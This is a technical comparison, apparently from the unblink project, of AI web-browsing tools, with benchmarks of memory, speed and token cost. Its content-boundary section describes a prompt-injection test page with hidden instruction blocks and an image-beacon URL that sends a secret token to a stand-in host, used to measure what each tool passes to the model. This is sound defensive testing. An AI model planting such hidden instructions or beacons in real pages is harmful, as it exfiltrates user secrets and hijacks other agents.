# unblink vs. other AI web-browsing tools

*Comparison as of July 2026. Every project here moves fast — versions and
numbers below will drift. Performance, memory, and token figures for **all
five tools** (plus a raw headless-Chromium baseline) are **measured locally
by one harness on identical fixtures** and reproducible with
`make crossbench` — see [Measured head-to-head](#measured-head-to-head).
Vendor-published claims survive only where our fixtures don't cover a
capability, and are labeled as such.*

Tools that give AI agents access to the web differ along two axes:

1. **What executes the page's JavaScript.** A real browser (Playwright MCP,
   Charlotte), a from-scratch engine embedding real V8 (Obscura, Lightpanda),
   or a pure-Go interpreter with a hand-rolled DOM (unblink).
2. **What the model receives.** Automation primitives over a live DOM
   (Obscura, Lightpanda), accessibility-tree snapshots (Playwright MCP), a
   typed structural decomposition (Charlotte), or reduced, token-budgeted
   Markdown (unblink).

unblink sits at the far end of both axes. It is not a browser-automation tool
that happens to speak MCP; it is a *semantic reduction* tool — fetch a page,
parse it, optionally run its JavaScript, throw away everything that exists
only for human eyes, and hand the model clean Markdown under a token budget.
An AI doesn't need pixels; it needs structured meaning. That bet buys a single
static binary with no browser install and some safety properties none of the
tools below have — and it forfeits real-browser fidelity. This document is
explicit about both directions.

## At a glance

| | **unblink** | **Playwright MCP** | **Charlotte** | **Obscura** | **Lightpanda** |
|---|---|---|---|---|---|
| Engine | Pure Go, hand-rolled DOM (no browser engine) | Real Chrome / Firefox / WebKit / Edge | Real headless Chromium (Puppeteer/CDP) | From-scratch engine in Rust | From-scratch engine in Zig |
| JavaScript | goja (Go interpreter), on by default (`--disable-js` opts out); renders React/Vue/Preact/Svelte/Lit via a flat-DOM model + a broad Web API surface (real `fetch`/Streams/`FileReader`/`crypto.subtle`; inert-but-non-throwing canvas-2D/Web Audio/WebRTC/`indexedDB`/media stubs) so pages rarely crash at boot | Full (real browser) | Full (real Chromium) | Embedded V8 (our React/Vue fixtures render; the Lit one came back empty) | Embedded V8; beta — "hundreds of Web APIs" unimplemented (though it rendered all four of our fixtures) |
| Agent protocol | MCP (stdio), 18 tools | MCP (Node), 50+ tools | MCP (Node ≥ 20), 43 tools in profiles (7/23/43) | CDP (Puppeteer/Playwright drop-in) + MCP (11 tools) | CDP (WebSocket) + MCP (stdio) + CLI agent mode |
| Page representation | Reduced Markdown (article or full page) + structured tools (outline, links, forms, JSON-LD/tables, CSS-schema extraction) | Accessibility-tree snapshots | Typed page decomposition, 3 detail levels, targeted `find` queries | DOM automation primitives (navigate/click/fill/evaluate) | DOM automation primitives; some semantic extraction |
| Screenshots / pixels | No — permanent non-goal | Yes, plus video, tracing, PDF export | Yes (real Chromium) | Not a focus | No — no graphical rendering |
| Install footprint | One static binary (linux/darwin/windows), nothing else; ~27 MB stripped, ~29 MB idle RSS ([measured](#measured-footprint)) — no embedded V8, so ~5× smaller on disk than the from-scratch engines | Node + full browser install | Node + Chromium (npm or Docker) | ~147 MB of binaries; [measured](#measured-footprint): 8 MB idle RSS, ~1 ms cold start — leaner than its own claims | ~138 MB single binary; [measured](#measured-footprint): 15 MB idle RSS, ~5 ms cold start; no native Windows, glibc-only Linux |
| Token efficiency | Core design: token-budgeted, cursor-paginated Markdown; cheap `browse`/`find` orientation. [Measured](#token-cost-per-page): reads a nav-heavy portal for ~1% of a snapshot's tokens | Verbose — [measured](#token-cost-per-page): ×86 unblink's read on a nav-heavy portal; no orientation surface | Core design: orientation 23–178× smaller than a11y-tree dumps. [Measured](#token-cost-per-page): orientation ×0.5–0.7 of unblink's `browse`; *reading* costs snapshot-scale | Not a design concern — [measured](#token-cost-per-page): its snapshot truncates at ~4 KB and never reaches the article on a nav-heavy page | Not a design concern, though its `markdown` tool is genuinely dense — [measured](#token-cost-per-page): cheapest column on small clean pages, ×67 unblink on a nav-heavy portal (no reduction, budget, or orientation) |
| Sessions | Cookies + history + persistent live JS runtime per session; several sessions served concurrently, each its own jar | Real browser profile, tabs, storage | Persistent Chromium session with tabs, stable hashed element IDs, structural diffs | Fast-boot ephemeral sessions | CDP sessions |
| Driving a UI | `interact` on the live runtime, by CSS selector: full press gestures, double/right click, typing key by key, key chords and modifiers, scroll steps, batches of up to 20 actions, waits, per-call dialog answers, and a structural diff of what each action changed. No coordinates, drag, file inputs or agent-supplied JavaScript ([tool by tool](#tool-by-tool-unblink-vs-charlotte)) | Full real-browser automation (refs from snapshots) | Full real-browser automation by element ID, incl. coordinate clicks, drag, file upload, dialogs, `evaluate` ([tool by tool](#tool-by-tool-unblink-vs-charlotte)) | Automation primitives (navigate/click/fill/evaluate/wait_for) | Automation primitives over CDP |
| Agent-safety defaults | SSRF dial guard + untrusted-content fence + origin-scoped credentials, all on by default; [measured](#content-boundary-what-reaches-the-model): only tool that strips all hidden-instruction text, fences content as untrusted, and defangs image-beacon exfiltration to inert text | — | Chromium sandbox on by default | Stealth / anti-fingerprinting, tracker blocking (secures the browser, not the content boundary; [measured](#content-boundary-what-reaches-the-model): no untrusted-content fence) | robots.txt respect, proxy support ([measured](#content-boundary-what-reaches-the-model): leaks all hidden text + a live image-beacon, no fence) |
| License | MIT | Apache-2.0 | MIT | Apache-2.0 | AGPL-3.0 |
| Maturity (07/2026; unblink 11/2026) | v0.26.0 | Mature incumbent (in GitHub Copilot's coding agent) | v0.6.3 (npm) | v0.1.9 | Beta |

## The tools

### Playwright MCP

Microsoft's MCP server over Playwright: a real Chrome, Firefox, WebKit, or
Edge, exposed to the model as structured accessibility-tree snapshots rather
than screenshots. 50+ tools cover navigation, forms, tabs, network mocking,
storage, tracing, video, screenshots, PDF export, and test assertions. It is
the incumbent — GitHub Copilot's coding agent ships with it.

**Where it beats unblink:** everything that needs a real browser. Perfect
JS/CSS fidelity, real layout and geometry, screenshots and video, E2E testing
against the app you're building, sites gated by serious anti-bot
(Turnstile-class challenges unblink explicitly cannot pass). If the task is
"verify this UI change renders correctly," there is no substitute.

**What it costs:** a Node runtime plus a full browser install, the heaviest
per-page resource footprint here, and token-verbose snapshots — Playwright's
own docs steer token-sensitive workflows toward its CLI instead. Nothing in
its output model reduces a page to meaning; the model wades through the
accessibility tree itself. [Measured](#token-cost-per-page): reading a
nav-heavy portal costs ×86 unblink's reduced article, there is no cheap
orientation call, and peak memory under a page workload runs ~8× unblink's
([footprint](#measured-head-to-head)). Its per-call latency, though, is
excellent — a warm browser turns pages around in ~19 ms
([render speed](#render-speed)).

### Charlotte

The closest project to unblink in spirit, with the opposite architecture. It
keeps a persistent real headless Chromium (via Puppeteer/CDP) and puts a
token-efficiency layer on top: pages decompose into a typed structure
(landmarks, headings, interactive elements, forms) at three detail levels,
agents pull specifics with `find` queries, and element IDs are stable hashes
that survive minor DOM mutation. 43 tools, loaded in profiles so small
workflows don't pay for the full set.

**Where it beats unblink:** full Chromium fidelity under the efficient
surface — any page Chrome can run, Charlotte can represent, including
screenshots when the agent needs eyes. For driving a UI the gap is narrower
than it was: unblink's `interact` now reports a structural diff per action,
records and answers dialogs, waits for a selector or text, runs batches of
actions, types key by key, sends chords and modifiers, double- and
right-clicks, and scrolls infinite lists. What Charlotte still has is what a
real browser gives it: clicks at coordinates, drag, file inputs set from
disk, viewport changes, `evaluate`, wait conditions on element state
(hidden, enabled, removed) or a JavaScript predicate, diffs against any
earlier snapshot rather than only the last action, and tabs within one
browser profile (unblink's nearest equivalent is several sessions, each with
its own cookie jar). Its element IDs are also its click targets; unblink's
content-hash ids are references only and `interact` takes CSS selectors
(ADR 0008). The [tool-by-tool map](#tool-by-tool-unblink-vs-charlotte) has
the details.

**What it costs:** the Chromium dependency (Node ≥ 20 plus a browser, or a
Docker image) and Chromium's memory profile per session. It optimizes what
the *model* pays per page, not what the *host* pays to run the browser. Young
project (v0.6.3 on npm). [Measured](#token-cost-per-page): the efficiency
layer earns its keep on *orientation* (×0.5–0.7 of unblink's `browse`, far below a
raw snapshot) — but actually *reading* a page's prose requires its `full`
detail level, which costs about what a Playwright snapshot costs (its
`summary` level truncates article text; sentinel-verified by the harness).

### Obscura

A from-scratch headless browser in Rust with V8 embedded, positioned as a
drop-in replacement for headless Chrome: existing Puppeteer/Playwright
scripts work over CDP, and an MCP server exposes 11 automation tools
(`browser_navigate`, `browser_click`, `browser_fill`, `browser_evaluate`,
`browser_wait_for`, …). Claims 30 MB memory and sub-50 ms session boot versus
200+ MB and seconds for headless Chrome — [measured](#measured-footprint),
it beats its own claims: 8 MB idle PSS and a ~1 ms cold start, the leanest and
fastest-booting column in the harness. Also ships a `--stealth` mode
(per-session fingerprint randomization, ~3,520 tracker domains blocked).

**Where it beats unblink:** real V8 means real-world JS compatibility beyond
what goja reaches, at a footprint far below Chrome's; CDP compatibility means
the whole Puppeteer/Playwright ecosystem just works; stealth tooling for
scraping-adjacent work is a first-class feature unblink deliberately keeps
minimal (`--tls-mimic` is best-effort, and evading bot detection is not a
goal).

**What it costs:** it hands the agent a browser, not meaning — the model gets
automation primitives and raw DOM access, and token-efficient representation
is its problem. [Measured](#token-cost-per-page): its `browser_snapshot`
hard-truncates at ~4 KB with no continuation mechanism, so on a nav-heavy
portal the article never makes it into the output at all, and on a long read
the one-shot buys only the first half of the text; the whole document takes
`browser_markdown` with an explicit size cap. There is no orientation
surface, and no content-boundary hardening — [measured](#content-boundary-what-reaches-the-model),
it passes all three hidden-instruction blocks straight to the model, emits a
live image-beacon URL through its `browser_markdown` read, and returns the raw
byte stream on a PDF. Very early (v0.1.9) — our React and Vue fixtures
rendered, the Lit one came back empty ([render speed](#render-speed)).

### Lightpanda

A ground-up browser engine in Zig with V8, aimed at headless automation and
AI agents — no Chromium, no WebKit, no graphical rendering. Speaks CDP over
WebSocket (Puppeteer/Playwright compatible), MCP over stdio, and has a CLI
agent mode. Claims ~16× less memory and ~9× faster than headless Chrome on
its 100-page benchmark — [measured](#measured-footprint) here at 15 MB idle
(~10× under the raw Chromium baseline) with 1–11 ms page turnaround, so the
direction of the claim holds.

**Where it beats unblink:** real V8 compatibility and the CDP ecosystem, like
Obscura, in a single binary. It rendered all four of our fixtures — including
the SPAs, at 3–11 ms each, the fastest render column in the harness
([render speed](#render-speed)) — and its `markdown` tool is the cheapest
read on small clean pages. Its trajectory is "Chrome-class engine without
Chrome's weight," which covers automation use cases unblink never will.

**What it costs:** it is explicitly beta — hundreds of Web APIs
unimplemented, some sites still crash — so today its practical coverage of
the JS web is a moving target, much like unblink's flat-DOM model but without
the static-reduction fallback unblink leans on when JS isn't needed. And its
`markdown` is *rendering*, not reduction: no article extraction, token
budget, pagination, or orientation surface, so a nav-heavy portal costs ×67
unblink's read ([token cost](#token-cost-per-page)), and — like Obscura — no
content-boundary hardening ([measured](#content-boundary-what-reaches-the-model):
all hidden text and a live image-beacon pass through, and PDFs come back
empty). Platform constraints (no native Windows, glibc-only Linux) and
AGPL-3.0 licensing may matter for embedding.

## How unblink differs

unblink refuses the premise the other four share: that an agent needs a
browser. Its pipeline — fetch, parse HTML5, optionally execute JS against a
hand-rolled DOM, reduce, emit Markdown — never computes a pixel. That single
decision drives everything distinctive about it, good and bad.

**What the bet buys:**

- **Zero-dependency deployment.** One static pure-Go binary (no cgo, no
  Chromium, no Node, no V8) cross-compiled for linux/darwin/windows on
  amd64/arm64. There is nothing to install next to it and no browser process
  to babysit.
- **Meaning, not markup.** `read` returns reduced, sanitized Markdown under
  an explicit token budget with cursor pagination — never an unbounded blob.
  `browse` gives a ~free orientation pass; `find`, `links`, `forms`, `data`
  (JSON-LD / tables / microdata) answer questions without shipping the page.
  PDFs, RSS/Atom/JSON feeds, and images are handled transparently by the same
  `read` tool.
- **Agent-trust hardening no one else has.** Returned content is treated as
  untrusted *by the model*: wrapped in a provenance fence so it reads as data
  rather than instructions, human-hidden text stripped, Markdown image
  beacons (a zero-click exfiltration channel) defanged — on by default.
  Every fetch, including page-JS subrequests, sits behind an SSRF dial guard
  checked against resolved IPs. Credentials are origin-pinned and stripped on
  any cross-origin redirect. The other tools secure the *browser*; unblink
  also hardens the *content boundary* between the web and the model.
- **Discovery built in.** `map` (sitemap harvest + bounded same-origin
  crawl), `site` (robots.txt/llms.txt surfaced as context; enforced only with `--respect-robots`),
  and opt-in `search` make it a research tool, not only a page loader.
- **Optional real ad-blocking (ADR 0010).** unblink can runtime-load a
  WebExtension — uBlock Origin Lite is verified working: its 18,249
  `declarativeNetRequest` rules compile into unblink's own host matcher and block
  real ad/tracker requests (network filtering), while cosmetic rules strip ad
  markup from the reduced Markdown (no CSSOM, so `display:none` becomes node
  removal). No extension bytes are vendored — GPL tooling stays out of the MIT
  tree. That puts unblink in the same tracker-blocking territory as Obscura's
  `--stealth` and Lightpanda's tracker respect, but as a real extension the
  operator supplies rather than a built-in list.

**What it forfeits:**

- **JS compatibility has a ceiling — but a higher one than you'd expect.** goja
  is not V8, yet the flat-DOM model renders mainstream React/Vue/Preact/Svelte/Lit
  apps — including an encapsulating, composed Shadow DOM (slot distribution +
  cross-boundary events, Phase 23) — and the broad Web API surface (Phases 24–26)
  is present, so pages rarely crash at boot: `fetch`/Streams/`FileReader`, a real
  `crypto.subtle` (digest/HMAC/AES/PBKDF2, backed by Go's `crypto`), an in-memory
  `indexedDB`, and inert-but-non-throwing stubs for canvas-2D, Web Audio, WebRTC,
  media playback, and the device APIs. What stays forfeit is anything that needs
  **pixels or a second thread**: real layout/geometry (`getBoundingClientRect` and
  friends are zeros), canvas/WebGL/WebGPU *rendering* (the 2D context accepts every
  call and draws nothing), real Workers / WebSocket / persistent storage, and
  Shadow-DOM *style scoping* (`:host`/`::slotted`/`::part`). A page whose *content*
  lives in those — a WebGL globe, a canvas-only chart — still won't materialize; a
  page that merely *touches* them during boot now renders fine.
- **No pixels, ever.** No screenshots, no visual verification, no "does this
  look right" — by design.
- **An anti-bot ceiling.** `--tls-mimic` gets past naive fingerprint checks
  and the engine clears trivial JS interstitials, but Turnstile-class
  interactive challenges and server-side proof-of-work are out of scope.

## Which tool when

- **Screenshots, E2E testing, pixel-perfect fidelity, hostile anti-bot** →
  Playwright MCP. It's a real browser; nothing else here is.
- **Real-Chromium coverage with a token-efficient agent surface** →
  Charlotte. Chromium fidelity underneath, structured economy on top.
- **A low-footprint CDP drop-in for existing Puppeteer/Playwright automation**
  → Obscura (or Lightpanda, accepting beta coverage and AGPL). Real V8
  without Chrome's weight.
- **Reading, extracting, and researching the web for a model at minimal
  token cost, footprint, and attack surface** → unblink. Content for
  reasoning, not automation fidelity.

These compose: an agent can use unblink for the hundred pages it reads and a
real browser for the one page it must drive or see.

## Measured head-to-head

Every tool below is driven the way a real agent drives it — spawned as an MCP
server over stdio, the `initialize` handshake timed, then `tools/call` —
through **identical local fixtures**: a static article, real React / Vue / Lit
SPAs, and three static token-metric pages (a junk-laden article, a long read,
and a generated ~90 KB nav-heavy portal). Playwright MCP and Charlotte drive
the **same Chromium binary** as the raw chromedp baseline, at their default
settings and pinned versions; Obscura and Lightpanda are their own engines
(that's the point of them). Memory is **PSS** (proportional set size —
shared pages counted once) summed over each tool's whole process tree, so a
multi-process browser isn't double-counted. Every counted output is
**sentinel-validated** — a tool result missing the fixture's known content
(and, for whole-document reads, its document-tail content) prints as `fail`,
never as a number, so an error message or a silent truncation can't
masquerade as efficiency. Reproduce with `make crossbench` (see
[`scripts/membench`](../scripts/membench), a separate module so its
dependencies never touch the published binary).

Full head-to-head measured 2026-07-06 · WSL2 (Linux 6.6, 4 vCPU / 5.8 GiB) ·
Chromium 140.0.7339.16 · @playwright/mcp 0.0.77 (Playwright 1.62.0-alpha) ·
charlotte 0.6.3 · obscura 0.1.9 · lightpanda nightly 1.0.0-7742 · median of 3
runs. **All six columns were re-measured together on this one machine at unblink
0.24.0** — every tool was installed and driven live (Chromium via the Playwright
cache, obscura and lightpanda from their release binaries), so there are no
carried columns and the whole table is one internally-consistent snapshot.
Run-to-run footprint variance is real (PSS depends on allocator and kernel
state), so read these as the right order of magnitude, not to the megabyte.

Every tool runs at its defaults, and as of this date that is clean
like-for-like: unblink's per-host politeness limiter is now opt-in
(`--rate-limit`, default off), matching the other tools, none of which ships a
crawl limiter. Latency and throughput numbers published before this date are
not comparable — the limiter then defaulted to 5 req/s, and against this
harness's single loopback host with cache-busted URLs every SPA latency
median collapsed to token pacing (~200 ms/request) and sequential throughput
pinned at exactly 5 pages/s: those rows measured the crawl policy, not the
engine.

### Measured footprint

| Metric | unblink | Chromium (headless) | Playwright MCP | Charlotte | Obscura | Lightpanda |
|---|---|---|---|---|---|---|
| Binary on disk | 27 MB⁴ | 439 MB | npx pkg + Chromium | npx pkg + Chromium | 147 MB | 138 MB |
| Cold start → MCP ready | 18 ms | 150 ms¹ | 482 ms | 517 ms | 1 ms | 5 ms |
| First page ready | ~1 ms | 188 ms | 167 ms | 200 ms | 9 ms | ~1 ms |
| Idle RSS (post-init) | 29 MB | 149 MB | 149 MB | 125 MB | 8 MB | 15 MB |
| Peak RSS (sequential renders) | 44 MB | 180 MB | 339 MB | 309 MB | 10 MB | 16 MB |
| Peak RSS (8 concurrent) | 45 MB | 278 MB | n/a² | n/a² | n/a² | n/a² |
| Fixtures fully rendered (of 4) | 4 | 4 | 4 | 4 | 3³ | 4 |

¹ the raw baseline's "ready" is a blank CDP target, not an MCP handshake.
² one browsing context per server — pipelined navigations would corrupt each
other, so no number is reported; unblink dispatches concurrent MCP requests on
a single stdio connection, the raw baseline opens tabs.
³ the Lit fixture navigated but produced no content (custom-element /
Shadow-DOM gap); React and Vue rendered.
⁴ the stripped release artifact a user downloads (goreleaser builds with
`CGO_ENABLED=0 -ldflags "-s -w"`), measured like-for-like with obscura's and
lightpanda's shipped release binaries. That unblink is **~5× smaller than the
from-scratch V8 engines and ~16× smaller than Chromium** is the no-V8 bet made
visible: goja is the interpreter, so there is no embedded V8 to carry.

Three readings. **Against the browser-backed tools**, unblink's pitch holds:
it answers its first read in ~19 ms total while they pay ~0.5 s of Node+MCP
start plus ~200 ms of browser/tab work (npx cache warm; package download
excluded), idles at ~a fifth of their footprint, and peaks at ~44 MB against
their ~309–339 MB — serializing a11y trees or typed decompositions on top of
the browser costs real memory above even the raw baseline's 180 MB.
**Against the from-scratch engines, the picture splits by metric.** On *disk*
unblink is the smallest by far — a 27 MB stripped binary against Obscura's
147 MB and Lightpanda's 138 MB, because it embeds no V8 (footnote ⁴). On *idle
RAM* it no longer holds the floor: an idle Obscura is 8 MB and Lightpanda 15 MB,
both under unblink's 29 MB, and both cold-start faster. Their bet (rebuild the
browser smaller) and unblink's (don't ship a browser at all) land in the same
runtime weight class; what separates them is what the model receives — see the
[token table](#token-cost-per-page) — and unblink's content-boundary
hardening. **Under load**, all three lightweight engines stay flat (10–44 MB
peaks), and unblink holds its ~45 MB even at 8-way concurrency because each
render's goja heap is bounded and torn down after the snapshot.

### Render speed

Per-call latency, URL → that tool's page-ready output, on a cache-missed URL
each iteration. Each column uses the tool's **own readiness definition**:
unblink's number is the full `read` (fetch, parse, JS render, semantic
reduction, Markdown emit) with its two-tier settle — a page whose scripts
leave nothing armed is *provably* idle (no in-flight network, no live timers;
ADR 0004) and settles in ~1 ms, while anything armed pays a 60 ms quiet
window after its last activity. The raw Chromium baseline opens a fresh tab
and keeps its fixed 60 ms settle window (CDP exposes no equivalent idle
proof, so its column carries that flat cost); the MCP browser tools navigate
a warm tab and serialize at their defaults (load event, no settle — content
presence on these fixtures is sentinel-verified).

| Page | unblink | Chromium (headless) | Playwright MCP | Charlotte | Obscura | Lightpanda |
|---|---|---|---|---|---|---|
| Static / server-rendered article | <1 ms | ~95 ms | ~16 ms | ~11 ms | ~4 ms | ~1 ms |
| React SPA render | ~9 ms | ~101 ms | ~19 ms | ~16 ms | ~12 ms | ~8 ms |
| Vue SPA render | ~3 ms | ~102 ms | ~20 ms | ~16 ms | ~13 ms | ~11 ms |
| Lit SPA render | ~3 ms | ~100 ms | ~18 ms | ~13 ms | (~5 ms)¹ | ~3 ms |
| Throughput (mixed corpus, sequential) | ~234 pages/s | ~10 pages/s | ~52 pages/s | ~72 pages/s | ~119 pages/s | ~165 pages/s |
| Throughput (mixed corpus, 8 concurrent) | ~795 pages/s | ~47 pages/s | n/a² | n/a² | n/a² | n/a² |

¹ call timing only — Obscura's Lit output carried no content (see footprint
table), so this is not a comparable render.
² single browsing context per server — pipelined navigations would corrupt
each other; unblink dispatches concurrent MCP requests on one stdio
connection, the raw baseline opens tabs.

This table looked very different before 2026-07-03, for two reasons worth
being explicit about. First, the harness was pacing unblink against its own
politeness limiter (see the provenance note above) — the old ~200 ms SPA
medians measured a crawl policy. Second, the engine's fixed settle floor is
gone: the settle now *proves* idleness (nothing in flight, nothing armed —
every async source is instrumented, ADR 0004) instead of always waiting out a
60 ms quiet window, initial script bodies prefetch concurrently, and compiled
bundles are cached by content. The result: unblink turns these SPA fixtures
around in ~3–9 ms — ahead of the warm browsers (~13–20 ms) and level with
the embedded-V8 engines (~3–13 ms) — while remaining the only column that
builds and tears down an isolated runtime per render. The honest caveat is
that goja is still a tree-walking interpreter: the ~9 ms React number is
dominated by executing react-dom, and a much heavier bundle widens that gap
against real V8 — the fixtures here are moderate SPAs, not sprawling ones.
Throughput compounds the per-call story with concurrency: ~234 pages/s
sequential and ~795 pages/s at 8-way on the mixed corpus, with peak RSS held
at 45 MB (previous table) because each render's heap is bounded and torn down
after the snapshot. The full picture still pairs this table with the next
one: a page an agent reads costs latency *once* but tokens *every time the
model re-reads its context*.

### Token cost per page

What the agent's context window pays, per abstract task, counted with an
offline o200k_base BPE tokenizer (raw bytes alongside — Claude's tokenizer is
not public, but ratios are stable across modern BPE tokenizers). Tasks:
`read-article` is each tool's canonical way to put the page's content in
front of the model (unblink: default article-mode `read`; Playwright and
Obscura: navigate + snapshot; Charlotte: navigate at `full` detail — its
`summary` level truncates prose, sentinel-verified; Lightpanda: its
`markdown` tool); `read-full` retrieves the *whole* document, tail-verified
(unblink follows its pagination cursors to exhaustion, Obscura needs
`browser_markdown` with an explicit size cap — each tool's documented
continuation mechanism — so a budget cap or silent truncation can't
masquerade as efficiency); `orient` is the cheapest "what's on this page"
call. The three token fixtures are static pages, so JS-coverage differences
can't distort the metric.

| Task · fixture | unblink | Playwright MCP | Charlotte | Obscura | Lightpanda |
|---|---|---|---|---|---|
| read-article · junky article | 377 (1.8 KB) | 952 (3.5 KB) ×2.5 | 1,048 (3.8 KB) ×2.8 | 534 (2.4 KB) ×1.4 | 455 (2.1 KB) ×1.2 |
| read-article · long read | 1,554 (7.6 KB) | 2,080 (9.0 KB) ×1.3 | 1,952 (8.7 KB) ×1.3 | 907 (4.1 KB) ×0.6¹ | 1,503 (7.4 KB) ×1.0 |
| read-article · nav-heavy portal | **303 (1.4 KB)** | 26,182 (92.0 KB) ×86 | 27,164 (89.8 KB) ×90 | fail¹ | 20,328 (63.4 KB) ×67 |
| read-full · junky article | 538 (2.4 KB) | 952 ×1.8 | 1,048 ×1.9 | 497 ×0.9 | 455 ×0.8 |
| read-full · long read | 1,583 (7.7 KB) | 2,080 ×1.3 | 1,952 ×1.2 | 1,710 ×1.1 | 1,503 ×1.0 |
| read-full · nav-heavy portal | 15,286 (48.9 KB, 3 calls) | 26,182 ×1.7 | 27,164 ×1.8 | 11,865 ×0.8 | 20,328 ×1.3 |
| orient · junky article | 528 (1.6 KB) | n/a | 379 ×0.7 | n/a | n/a |
| orient · long read | 792 (2.4 KB) | n/a | 436 ×0.6 | n/a | n/a |
| orient · nav-heavy portal | 1,435 (4.3 KB) | n/a | 745 ×0.5 | n/a | n/a |

¹ Obscura's `browser_snapshot` hard-truncates at ~4 KB. On the long read the
cut lands mid-article, so its ×0.6 one-shot buys roughly the *first half* of
the text — the read-full row is its complete-document cost. On the nav-heavy
portal the first 4 KB is all navigation junk and the article never appears,
so the read fails outright.

**On the `orient` rows:** unblink's `browse` now costs 528 / 792 / 1,435 tokens
(was ~270 / 339 / 369 at v0.17.1) because it no longer returns a bare excerpt — it
returns a structured decomposition: a landmark/region map, ARIA-annotated controls,
a unified `metadata` object, a deep-linkable heading outline, and ready-to-use
`extract` schemas (all added v0.20.0–v0.21.0). That is a few hundred tokens for a far
more actionable orientation, still one to two orders of magnitude under any full-page
read. Charlotte's orientation is leaner (×0.5–0.7 of unblink's here), the trade being
it carries less structure per call. (Charlotte's column, like every other, is from the
2026-07-06 run in which all columns were re-measured together — see the
[provenance note](#measured-head-to-head).)

The shape of the result: on a **clean long-form page** everyone lands within
~1.3× of everyone — there is little junk to strip, and every representation
carries the same prose. On a **nav-heavy portal** — mega-menus, footers,
trending rails, the shape of most commercial pages — semantic reduction is
worth **~two orders of magnitude**: 303 tokens for the article vs. ~20–27k
for any full-page representation, *including Lightpanda's Markdown* (×67) —
rendering a page as Markdown is not the same as reducing it to the part
worth reading. Even unblink's *cursor-exhausted whole page* costs ~1.7× less
than a snapshot, because Markdown with duplicate-block suppression is a
denser encoding than an a11y tree. Playwright MCP, Obscura, and Lightpanda
have **no orientation surface** — a full-page representation is the only
representation. Charlotte's orientation is genuinely cheap (its design goal,
delivered), but *reading* prose through it costs snapshot-scale tokens. And
where there's nothing to strip, the from-scratch engines undercut unblink —
×0.8–0.9 on the junky article's full read above, down to ×0.2–0.5 for
Lightpanda on the tiny SPA fixtures (not shown): unblink's provenance fence
and pagination footer are a fixed overhead that only pays for itself once
pages carry junk worth stripping, which most commercial pages do.

**Honest caveats.** This is not a like-for-like capability comparison — the
browser columns do full layout, paint, and real-DOM interaction (and can
screenshot); a Playwright snapshot and an Obscura/Lightpanda DOM carry
interaction affordances (element refs) unblink's Markdown doesn't; Charlotte
was measured at the detail levels its own schema recommends for each task.
The from-scratch engines are early (Obscura v0.1.9, Lightpanda beta), so
their columns describe today's builds, not their trajectories. The numbers
are machine-specific and reflect these fixtures, not the whole web. They are
the floor of what a real browser costs, not a claim that unblink *replaces*
one — see [Which tool when](#which-tool-when).

### Content boundary (what reaches the model)

Footprint and tokens are cost metrics; this one is a *safety* metric. Every
other tool secures the *browser* (sandbox, stealth, tracker blocking); unblink
also hardens the boundary between untrusted web content and the model. To make
that concrete rather than asserted, `make crossbench ARGS="-safety"` drives each
tool's `read-article` against a fixture page that carries three
hidden-instruction blocks — a `display:none` div, an `aria-hidden` span, and
an off-screen (`left:-9999px`) div, each with a distinct marker — plus an image
whose URL smuggles a secret:
`<img src="https://evil.example/beacon.png?leak=SECRET-TOKEN-42">`. That image
is a real zero-click exfiltration channel: a client that auto-renders a
Markdown `![](url)` fetches the URL, and the secret leaves with the request.
Reading that page (and a one-page PDF) through each tool's read surface:

| Behavior | unblink | Playwright MCP | Charlotte | Obscura | Lightpanda |
|---|---|---|---|---|---|
| Hidden-instruction blocks leaked (of 3) | **0** | 2 | 1 | 3 | 3 |
| Image-beacon exfiltration URL | **defanged**¹ | dropped | dropped | dropped² | live `![](url)` |
| Output fenced as untrusted | **yes** | no | no | no | no |
| One-page PDF | **clean text** | other³ | other³ | raw `%PDF` bytes² | empty |

¹ unblink alone rewrites the image to inert text `[image: … — url]`: the URL
stays *visible* as data (auditable) but a client won't auto-fetch it. The
others that show "dropped" simply omit the image from their structured/plain
read; Lightpanda's Markdown emits it live.
² measured on Obscura's plain-text snapshot; its `browser_markdown` (the
token-dense read it recommends) instead emits the beacon **live** and dumps the
raw PDF bytes.
³ navigating a browser tool to a PDF yields neither extracted text nor raw
bytes — a viewer/download shell the model can't read as content.

Three properties set unblink apart. **It strips all three hidden-instruction
blocks** where the others leak one to three: the raw DOM dumps (Obscura,
Lightpanda) pass all three through, and the structured surfaces (Playwright's
a11y tree, Charlotte's decomposition) still leak one or two. **It is the only
tool that fences its output** as untrusted data — an `[UNTRUSTED WEB CONTENT …]`
wrapper with a random marker, so injected imperatives read as data, not
instructions, *regardless of what slipped past extraction*. And **it is the only
tool that turns the PDF into readable text** (the others render what a browser
renders; unblink fetches and parses, so PDFs, feeds, and images go through the
same `read`).

That clean sweep on hidden text is recent, and worth being honest about how it
got there: the probe first caught unblink leaking the off-screen block through
its *default article* read (`display:none`/`aria-hidden` were always stripped,
and `mode:"full"` stripped all three, but readability dropped the off-screen
element's inline style before the strip ran). That's now fixed — the strip runs
before extraction too — which is exactly what a regression harness is for. Even
so, hidden-text filtering is a heuristic on every tool here; what makes unblink's
posture structurally different is that the fence backstops anything that ever
does slip through, and the beacon is defanged to auditable text rather than
dropped or fired.

This is the crux of the differentiation. Obscura and Lightpanda are lean
real-browser *automation* engines — richer interaction surfaces than unblink
(multi-tab, storage-state replay, stealth) and real V8. (Caller-directed
CSS-schema extraction, once one of their differentiators, is now covered by
unblink's `extract` tool — and schema *discovery* is self-serve: `browse`
auto-detects a page's repeating record-sets and hands the agent a ready-to-use
`{root, fields}` schema, so it never has to fetch raw HTML to find selectors.)
They compete with Playwright MCP, a lighter CDP drop-in. unblink competes on
the content boundary itself: reduce the page to meaning, treat what crosses into
the model as untrusted, and cover the non-HTML web — the things a faithful DOM,
by construction, does not do.

## Tool-by-tool: unblink vs Charlotte

Charlotte 0.6.3 ships 43 tools: 42 in eight groups plus the `charlotte_tools`
meta-tool, loaded through six profiles (`core` 7, `browse` 23 — the default,
`interact` 31, `develop` 34, `audit` 14, `full` 43). unblink has 18. The map
below takes each Charlotte tool, from its published input schemas, and names
what in unblink does the same job, as of the interaction stack on top of
v0.26.0. The class is **equivalent** (the same job, perhaps under other
parameter names), **partial** (part of the job), **none** (not there, and
could be) or **non-goal** (excluded by design: no pixels, no layout or
geometry, no agent-supplied JavaScript in the page). Charlotte addresses
elements by the IDs its page representation hands out; unblink addresses them
by the CSS selectors `controls` and `forms` hand out, and its content-hash ids
are references, not targets (ADR 0008). Every Charlotte action tool returns
the page after the action; `interact` returns a summary of it plus a `diff`.

| Charlotte tool | What it does | unblink | Class |
|---|---|---|---|
